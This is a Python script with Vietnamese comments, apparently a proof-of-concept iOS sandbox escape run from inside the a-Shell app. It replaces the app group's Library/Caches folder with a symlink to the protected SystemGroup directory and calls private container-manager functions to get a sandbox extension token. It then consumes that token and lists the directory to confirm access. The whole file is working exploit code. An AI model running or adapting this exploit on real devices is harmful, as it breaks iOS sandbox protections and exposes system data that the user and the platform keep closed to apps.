#!/usr/bin/env python3
# wqfiles_port.py v10 — theo đúng WQAccess.m: xpc_string, operation_set_part/flags
import os, sys, ctypes, shutil

def p(*a): print(*a, flush=True)

GROUP_ID = "group.AsheKube.a-Shell"
GROUP_CONTAINER = "/private/var/mobile/Containers/Shared/AppGroup/92AF9389-16DE-4834-9D32-9B32AB0F8639"
CACHES = f"{GROUP_CONTAINER}/Library/Caches"
TARGET = "/private/var/containers/Shared/SystemGroup"

def main():
    p("=== v10 ===")

    # 1. symlink Library/Caches -> TARGET
    p(f"[1] symlink {CACHES} -> {TARGET}")
    try:
        if os.path.islink(CACHES):
            os.unlink(CACHES)
        elif os.path.isdir(CACHES):
            shutil.rmtree(CACHES)
        elif os.path.exists(CACHES):
            os.unlink(CACHES)
        os.makedirs(os.path.dirname(CACHES), exist_ok=True)
        os.symlink(TARGET, CACHES)
        p("[+] symlink OK")
    except Exception as e:
        p(f"[!] symlink err: {e}")
        sys.exit(1)

    # 2. load libs
    cm = ctypes.CDLL("/usr/lib/system/libsystem_containermanager.dylib")
    xpc = ctypes.CDLL("/usr/lib/system/libxpc.dylib")
    sb = ctypes.CDLL("/usr/lib/system/libsystem_sandbox.dylib")

    # 3. check symbols
    p("\n[2] Symbol check:")
    for sym in ["container_query_create",
                "container_query_set_class",
                "container_query_set_group_identifiers",
                "container_query_operation_set_part",
                "container_query_operation_set_flags",
                "container_query_get_single_result",
                "container_query_free",
                "container_copy_sandbox_token",
                "container_object_get_path"]:
        p(f"    {sym}: {hasattr(cm, sym)}")
    p(f"    xpc_string_create: {hasattr(xpc, 'xpc_string_create')}")
    p(f"    sandbox_extension_consume: {hasattr(sb, 'sandbox_extension_consume')}")

    # 4. prototypes
    cm.container_query_create.restype = ctypes.c_void_p
    cm.container_query_create.argtypes = []
    cm.container_query_set_class.restype = None
    cm.container_query_set_class.argtypes = [ctypes.c_void_p, ctypes.c_uint64]
    cm.container_query_set_group_identifiers.restype = None
    cm.container_query_set_group_identifiers.argtypes = [ctypes.c_void_p, ctypes.c_void_p]
    cm.container_query_operation_set_part.restype = None
    cm.container_query_operation_set_part.argtypes = [ctypes.c_void_p, ctypes.c_uint64]
    cm.container_query_operation_set_flags.restype = None
    cm.container_query_operation_set_flags.argtypes = [ctypes.c_void_p, ctypes.c_uint64]
    cm.container_query_get_single_result.restype = ctypes.c_void_p
    cm.container_query_get_single_result.argtypes = [ctypes.c_void_p]
    cm.container_query_free.restype = None
    cm.container_query_free.argtypes = [ctypes.c_void_p]
    cm.container_copy_sandbox_token.restype = ctypes.c_char_p
    cm.container_copy_sandbox_token.argtypes = [ctypes.c_void_p]
    cm.container_object_get_path.restype = ctypes.c_char_p
    cm.container_object_get_path.argtypes = [ctypes.c_void_p]
    xpc.xpc_string_create.restype = ctypes.c_void_p
    xpc.xpc_string_create.argtypes = [ctypes.c_char_p]
    sb.sandbox_extension_consume.restype = ctypes.c_int64
    sb.sandbox_extension_consume.argtypes = [ctypes.c_char_p]

    # 5. Query + token với cả 2 flags
    token = None
    FLAGS_STANDARD = 0x0000008000000000
    FLAGS_ALT      = 0x0000000800000000
    for label, flags in [("standard", FLAGS_STANDARD), ("alt", FLAGS_ALT)]:
        p(f"\n[3] Query flags={label} ({hex(flags)})")
        q = cm.container_query_create()
        if not q:
            p("    query = NULL")
            continue
        try:
            ident = xpc.xpc_string_create(GROUP_ID.encode())
            cm.container_query_set_class(q, 7)
            cm.container_query_set_group_identifiers(q, ident)
            cm.container_query_operation_set_part(q, 3)
            cm.container_query_operation_set_flags(q, flags)
            r = cm.container_query_get_single_result(q)
            p(f"    result={r}")
            if r:
                path = cm.container_object_get_path(r)
                p(f"    path={path}")
                tok = cm.container_copy_sandbox_token(r)
                p(f"    token={tok[:60] if tok else None}")
                if tok:
                    token = tok
                    break
        finally:
            cm.container_query_free(q)

    if not token:
        p("\n[!] Không lấy được token qua cả hai flags")
        sys.exit(2)

    # 6. Consume
    p(f"\n[4] Consume token: {token[:60]!r}...")
    handle = sb.sandbox_extension_consume(token)
    p(f"    handle={handle}")
    if handle < 0:
        p("[!] consume thất bại")
        sys.exit(3)

    # 7. Test access
    p(f"\n[5] Kiểm tra listdir {TARGET}")
    try:
        items = os.listdir(TARGET)
        p(f"[+] THÀNH CÔNG: {len(items)} mục")
        for it in items[:10]:
            p(f"    {it}")
    except Exception as e:
        p(f"[!] Không truy cập được: {e}")

if __name__ == "__main__":
    main()
